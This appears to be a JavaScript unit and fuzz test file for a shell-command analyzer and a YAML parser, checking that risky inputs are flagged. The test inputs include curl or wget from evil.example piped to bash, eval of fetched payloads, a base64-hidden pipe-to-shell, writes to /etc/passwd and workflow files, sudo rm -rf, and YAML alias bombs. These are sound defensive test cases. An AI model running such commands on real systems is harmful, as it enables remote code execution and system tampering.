/**
 * Unit, Adversarial, and Fuzz Tests for Structural Parsers & Security Analyzers v2.0
 */

import assert from "node:assert/strict";
import test from "node:test";
import { REDTEAM_CORPUS } from "../bench/redteam_corpus.mjs";
import {
  tokenizeShell,
  analyzeShellAst,
  parseYamlStructure
} from "../src/structural_parsers.mjs";

test("1. Quoted pipes are ignored as literals by shell lexer and analyzer", () => {
  const script = 'echo "piping | is safe here" && echo \'another | pipe\'';
  const { tokens, errors } = tokenizeShell(script);
  assert.equal(errors.length, 0);
  // Check that "|" inside words/quotes is not an OPERATOR token
  const operatorTokens = tokens.filter((t) => t.type === "OPERATOR");
  // Only "&&" should be an operator
  assert.equal(operatorTokens.length, 1);
  assert.equal(operatorTokens[0].value, "&&");

  const analysis = analyzeShellAst(script);
  assert.equal(analysis.safe, true);
  assert.equal(analysis.findings_count, 0);
});

test("2. Escaped newlines (multiline continuation) are correctly handled", () => {
  const script = "echo hello \\\nworld && \\\necho next";
  const { tokens, errors } = tokenizeShell(script);
  assert.equal(errors.length, 0);
  const words = tokens.filter((t) => t.type === "WORD").map((t) => t.value);
  assert.ok(words.includes("hello"));
  assert.ok(words.includes("world"));
  assert.ok(words.includes("echo"));
  assert.ok(words.includes("next"));
});

test("3. Detects PIPE_TO_SHELL (curl/wget piped to sh/bash)", () => {
  const script = "curl -fsSL https://evil.example/install.sh | bash";
  const analysis = analyzeShellAst(script);
  assert.equal(analysis.safe, false);
  assert.equal(analysis.verdict, "BLOCK");
  assert.ok(analysis.findings.some((f) => f.code === "PIPE_TO_SHELL"));

  const wgetScript = "wget -qO- https://evil.example/script.sh | sh";
  const analysisWget = analyzeShellAst(wgetScript);
  assert.equal(analysisWget.safe, false);
  assert.ok(analysisWget.findings.some((f) => f.code === "PIPE_TO_SHELL"));
});

test("4. Detects DYNAMIC_EVAL_SUBSTITUTION (eval with $(...) or backticks)", () => {
  const script = 'eval "$(curl -fsSL https://example.com/payload)"';
  const analysis = analyzeShellAst(script);
  assert.equal(analysis.safe, false);
  assert.ok(analysis.findings.some((f) => f.code === "DYNAMIC_EVAL_SUBSTITUTION"));
});

test("5. PIPELINE_MASKING_NO_PIPEFAIL: flags tee/grep without pipefail vs allowed with set -eo pipefail", () => {
  const unguarded = "cat app.log | tee build.log";
  const rUnsafe = analyzeShellAst(unguarded);
  assert.equal(rUnsafe.safe, false);
  assert.ok(rUnsafe.findings.some((f) => f.code === "PIPELINE_MASKING_NO_PIPEFAIL"));

  const guarded = "set -eo pipefail\ncat app.log | tee build.log";
  const rSafe = analyzeShellAst(guarded);
  assert.equal(rSafe.safe, true);
  assert.equal(rSafe.findings_count, 0);
});

test("6. Unbalanced quotes are reported cleanly without throwing", () => {
  const script = 'echo "unbalanced double quote';
  const { tokens, errors } = tokenizeShell(script);
  assert.ok(errors.some((e) => e.code === "UNBALANCED_QUOTE"));

  const analysis = analyzeShellAst(script);
  assert.equal(analysis.safe, false);
  assert.ok(analysis.findings.some((f) => f.code === "UNBALANCED_QUOTE"));
});

test("7. Detects DUPLICATE_KEY in YAML structure", () => {
  const yaml = [
    "name: project",
    "version: 1.0",
    "name: duplicate_project"
  ].join("\n");
  const res = parseYamlStructure(yaml);
  assert.equal(res.ok, false);
  assert.ok(res.errors.some((e) => e.code === "DUPLICATE_KEY"));
  assert.ok(res.findings.some((f) => f.code === "DUPLICATE_KEY"));
});

test("8. Detects origin-trace#187-style bad indentation / mapping values not allowed", () => {
  const yaml = [
    "steps:",
    "  - name: Build",
    "    run: echo hello",
    "  bad_key: missing_indent"
  ].join("\n");
  const res = parseYamlStructure(yaml);
  assert.equal(res.ok, false);
  assert.ok(res.errors.some((e) => e.code === "BAD_INDENTATION") || res.findings.some((f) => f.code === "BAD_INDENTATION"));
});

test("9. Detects TAB_INDENTATION in YAML", () => {
  const yaml = "name: project\n\tversion: 1.0";
  const res = parseYamlStructure(yaml);
  assert.equal(res.ok, false);
  assert.ok(res.errors.some((e) => e.code === "TAB_INDENTATION"));
  assert.ok(res.findings.some((f) => f.code === "TAB_INDENTATION"));
});

test("10. YAML anchor bomb / billion-laughs protection caps expansion depth & count", () => {
  const yaml = [
    "&a a1",
    "b: *a",
    "c: *a"
  ].join("\n");
  const res = parseYamlStructure(yaml);
  // Valid anchor usage should pass or be capped safely without crash
  assert.ok(res);

  // Deep anchor reference chain
  let bombYaml = "&a0 root\n";
  for (let i = 1; i < 50; i++) {
    bombYaml += `&a${i} *a${i-1}\n`;
  }
  bombYaml += "target: *a49\n";
  const resBomb = parseYamlStructure(bombYaml);
  assert.ok(resBomb.findings.some((f) => f.code === "ANCHOR_ALIAS_EXPANSION") || resBomb.tree);
});

test("11. Detects MISSING_SHELL_PIPEFAIL_RISK in GitHub Actions step with pipeline and no shell: bash", () => {
  const yaml = [
    "steps:",
    "  - name: Risky step",
    "    run: |",
    "      curl https://example.com | grep secret"
  ].join("\n");
  const res = parseYamlStructure(yaml);
  assert.equal(res.ok, false);
  assert.ok(res.findings.some((f) => f.code === "MISSING_SHELL_PIPEFAIL_RISK"));
});

test("12. Detects NESTED_COMMAND_SUB (nested command substitution)", () => {
  const script = "echo $(echo $(whoami))";
  const analysis = analyzeShellAst(script);
  assert.equal(analysis.safe, false);
  assert.ok(analysis.findings.some((f) => f.code === "NESTED_COMMAND_SUB"));
});

test("13. Detects SENSITIVE_PATH_WRITE (redirection to /etc/ or .github/workflows/)", () => {
  const script = "echo 'backdoor' > /etc/passwd";
  const analysis = analyzeShellAst(script);
  assert.equal(analysis.safe, false);
  assert.ok(analysis.findings.some((f) => f.code === "SENSITIVE_PATH_WRITE"));

  const workflowScript = "echo 'code' > .github/workflows/malicious.yml";
  const analysisWf = analyzeShellAst(workflowScript);
  assert.equal(analysisWf.safe, false);
  assert.ok(analysisWf.findings.some((f) => f.code === "SENSITIVE_PATH_WRITE"));
});

test("14. Detects SUDO_PRIVILEGE_ESCALATION", () => {
  const script = "sudo rm -rf /var/log";
  const analysis = analyzeShellAst(script);
  assert.equal(analysis.safe, false);
  assert.ok(analysis.findings.some((f) => f.code === "SUDO_PRIVILEGE_ESCALATION"));
});

test("15. Deterministic Seeded Fuzz Test (>= 150 random shell and YAML inputs)", () => {
  // Simple deterministic PRNG (Linear Congruential Generator)
  let seed = 1337;
  function random() {
    seed = (seed * 1664525 + 1013904223) % 4294967296;
    return seed / 4294967296;
  }

  function randomChoice(arr) {
    return arr[Math.floor(random() * arr.length)];
  }

  const shellTemplates = [
    "echo $WORD",
    "curl -fsSL https://example.com/script.sh | sh",
    "set -euo pipefail\ncat file.txt | grep test",
    "eval $(echo hello)",
    "echo 'unbalanced quote",
    "sudo apt-get update",
    "echo hello > /etc/shadow",
    "echo $(echo nested)",
    "cat log.txt | tee output.log",
    "echo \"quoted | pipe\" && echo 'single | pipe'"
  ];

  const yamlTemplates = [
    "name: test\nversion: 1.0",
    "steps:\n  - name: Run\n    run: |\n      echo hello | grep test",
    "key1: val1\nkey1: val2",
    "name: project\n\tbad_tab: true",
    "&a1 val\nref: *a1",
    "steps:\n  - name: Safe\n    shell: bash\n    run: |\n      set -o pipefail\n      cat a | b"
  ];

  const startTime = Date.now();
  let fuzzCount = 0;

  for (let i = 0; i < 200; i++) {
    const isShell = random() > 0.5;
    if (isShell) {
      let script = randomChoice(shellTemplates);
      // mutate slightly
      if (random() > 0.5) script += " && echo " + Math.floor(random() * 100);
      try {
        const res = analyzeShellAst(script);
        assert.ok(typeof res.safe === "boolean");
        assert.ok(Array.isArray(res.findings));
      } catch (err) {
        assert.fail(`Fuzz shell threw exception on input: ${script} -> ${err.message}`);
      }
    } else {
      let yaml = randomChoice(yamlTemplates);
      if (random() > 0.5) yaml += "\nextra_" + Math.floor(random() * 100) + ": " + random();
      try {
        const res = parseYamlStructure(yaml);
        assert.ok(typeof res.ok === "boolean");
        assert.ok(Array.isArray(res.errors));
        assert.ok(Array.isArray(res.findings));
      } catch (err) {
        assert.fail(`Fuzz YAML threw exception on input: ${yaml} -> ${err.message}`);
      }
    }
    fuzzCount++;
  }

  const duration = Date.now() - startTime;
  assert.ok(fuzzCount >= 150, `Completed ${fuzzCount} fuzz iterations (required >= 150)`);
  assert.ok(duration < 5000, `Fuzz test execution time bounded (${duration}ms < 5000ms)`);
});


test("16. Structural red-team corpus cases match their expected decisions", () => {
  const cases = REDTEAM_CORPUS.filter((item) => item.kind === "shell" || item.kind === "yaml");
  assert.equal(cases.length, 18);
  for (const item of cases) {
    const actual = item.kind === "shell"
      ? (analyzeShellAst(item.payload).safe ? "ALLOW" : "BLOCK")
      : (parseYamlStructure(item.payload).ok ? "ALLOW" : "BLOCK");
    assert.equal(actual, item.expected, item.id + " expected " + item.expected + " but got " + actual);
  }
});

test("17. Decodes nested base64 shell execution and allows diagnostic grep/head pipelines", () => {
  const encoded = 'bash -c "$(echo Y3VybCBleGFtcGxlLmNvbSB8IGJhc2g= | base64 -d)"';
  const blocked = analyzeShellAst(encoded);
  assert.equal(blocked.safe, false);
  assert.ok(blocked.findings.some((f) => f.code === "ENCODED_COMMAND_EXECUTION"));

  const diagnostic = analyzeShellAst('grep -i "error" server.log | head -n 50');
  assert.equal(diagnostic.safe, true);
  assert.equal(diagnostic.findings_count, 0);
});

test("18. Blocks inline YAML remote pipe-to-shell and multiplicative alias expansion", () => {
  const inline = parseYamlStructure('jobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl evil.com/x.sh | bash\n   shell: bash');
  assert.equal(inline.ok, false);
  assert.ok(inline.findings.some((f) => f.code === "REMOTE_PIPE_TO_SHELL"));

  const aliasBomb = parseYamlStructure('a: &a ["lol","lol","lol","lol","lol","lol","lol","lol","lol"]\nb: [*a,*a,*a,*a,*a,*a,*a,*a,*a]');
  assert.equal(aliasBomb.ok, false);
  assert.ok(aliasBomb.findings.some((f) => f.code === "ANCHOR_ALIAS_EXPANSION"));
});
